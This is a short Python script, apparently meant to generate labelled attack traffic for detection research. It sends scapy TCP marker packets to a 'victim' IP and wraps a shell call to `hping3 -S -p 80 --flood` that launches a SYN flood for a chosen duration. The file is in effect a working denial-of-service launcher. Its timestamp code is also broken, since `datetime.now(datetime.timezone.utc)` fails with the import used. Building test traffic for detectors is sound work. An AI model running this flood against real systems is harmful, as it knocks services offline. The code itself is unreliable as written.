from scapy.all import send, IP, TCP
from datetime import datetime
from os import system
from time import sleep

def send_marker(marker_type, victim_ip):
    marker_packet = IP(dst=victim_ip)/TCP(
        dport=9999,  # Special port for markers
        flags="E",  # Flags ECN-Echo (not common)
        seq=0x4D41524B if marker_type == "start" else 0x454E444D  # "MARK" o "ENDM" en hex
    )
    send(marker_packet, verbose=0)

def simulate_attack(victim_ip, type_attack="syn_flood", duration=60):
    # Send start marker of the attack
    send_marker("start", victim_ip)
    start_time = datetime.now(datetime.timezone.utc).isoformat()
    
    # Run the attack
    if type_attack == "syn_flood":
        system(f"hping3 -S -p 80 --flood {victim_ip} &")
    else:
        raise Exception("The selected type attack is not correct")
    
    # Wait for the duration of the attack
    sleep(duration)
    
    # Stop attck and send end marker of the attck
    if type_attack == "syn_flood":
        system("pkill hping3")
    send_marker("end", victim_ip)
    end_time = datetime.now(datetime.timezone.utc).isoformat()
    
    return start_time, end_time